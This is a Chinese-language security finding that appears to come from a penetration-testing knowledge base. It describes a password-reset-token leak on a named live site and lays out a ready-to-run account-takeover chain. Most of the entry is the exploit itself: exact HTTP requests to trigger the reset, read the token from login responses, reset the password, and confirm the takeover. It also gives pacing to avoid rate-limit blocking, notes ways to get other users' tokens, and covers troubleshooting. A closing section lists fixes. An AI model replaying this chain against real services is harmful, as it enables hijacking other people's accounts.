## 前置条件
- 目标为 Express + Drizzle/Postgres 的 SPA（swapnivo.org / Replit 部署实证）；用户对象序列化未做字段白名单。
- 一个自有账号：/api/signup 注册即 emailVerified:true，无需邮箱验证。
- 链路不依赖发信功能：forgot-password 先把 token 写入 users 行、再发信，发信抛异常返回 500 也不回滚（本靶标发信路径即损坏，链路照常成立）。
- 接管他人账号的前提是能读到其任一次 /api/signin 或 /api/auth/user 响应体：自身会话调试、XSS、前端/第三方 SDK 日志、HAR/代理抓包、共享终端缓存等任一途径。本条目验证口径为自有账号自读响应（合规验证）；对他人账号的实用性取决于上述读取途径是否存在。

## 链路（4 步，≤1 req/3s）
① 触发服务端生成 256bit（64hex）重置 token 并落库（有效期 1 小时；发信 500 也不回滚）：
```
POST /api/forgot-password
Content-Type: application/json

{"email":"<自有账号邮箱>"}
```
→ 200 统一话术（发信正常）或 500 {"message":"Failed to process request"}（发信损坏）——两种返回都代表 token 已写库。

② 从登录响应读出明文重置凭据：
```
POST /api/signin
Content-Type: application/json

{"email":"<自有账号邮箱>","password":"<原密码>"}
```
→ 200 响应体含 "passwordResetToken":"<64hex>"（实测样本前缀 6dde11ce…）与 "passwordResetTokenExpiry":"<+1h ISO8601>"，另含 verificationCode 等同表敏感字段。

③ 会话内任意时刻同一 token 持续回显（响应无 Cache-Control / Referrer-Policy）：
```
GET /api/auth/user
Cookie: connect.sid=<会话cookie>
Accept: application/json
```
→ 200 同一用户对象，仍含 passwordResetToken / passwordResetTokenExpiry。

④ 仅凭泄露的 token 重置密码（无需原密码、无邮箱交互）：
```
POST /api/reset-password
Content-Type: application/json

{"token":"<64hex>","password":"<新密码>"}
```
→ 200 {"message":"Password reset successfully"}

⑤ 验证接管：新密码 /api/signin → 200 返回用户对象；旧密码 → 401 {"message":"Invalid email or password"}。

## 判据（成立条件）
- /api/signin 或 /api/auth/user 响应 JSON 出现非 null 的 passwordResetToken（64hex）+ passwordResetTokenExpiry → 泄露成立。
- 用该 token reset-password 返回 "Password reset successfully"，且旧密码登录 401 → 接管成立。
- expiry 为请求 forgot-password 后 +1 小时，窗口内 token 一直有效。

## 失败时的常见原因
- "Reset link has expired"：token 过期（>1h）→ 重跑步骤①②取新 token。
- signin 响应里 passwordResetToken 为 null：还没触发过 forgot-password → 先打一发步骤①；发信正常的目标上没有 500 oracle，直接以该字段是否非 null 为准。
- 响应里根本没有 passwordResetToken 键：该部署对用户对象做了列裁剪/白名单 → 此路不通，按 negative 收口。
- 高频请求触发 Replit 边缘 403/134 拦截：保持 ≤1 req/3s。

## 关联与修正
- 推翻 KB#757（verify-email/forgot-password 邮箱枚举条目）负面情报中「服务端发信损坏时 password_reset_token 永不写库」的推断：finding_id=263 直接实测 500 后 token 仍落库且可用。757 中「reset-password 无注入/爆破 oracle」的负面结论仍然成立（token 不可预测）。
- 与 KB#751（signup 注入 passwordResetToken 死路）不冲突：本链不需要客户端注入 expiry——token 与 expiry 都是服务端生成后从响应里白送的。
- signup 即 emailVerified:true，同一响应对象还回显 verificationCode/verificationCodeExpiry：站点若启用邮箱验证，同样的泄露面可拿 OTP，顺带留意。

## 修复方向（写报告用）
- 用户对象序列化改字段白名单，剔除 password_reset_token / password_reset_token_expiry / verification_code / verification_code_expiry。
- forgot-password 的写库与发信包进事务，或先发信后落库，异常时清理 token。
- /api/auth/user 等响应加 Cache-Control: no-store 与 Referrer-Policy。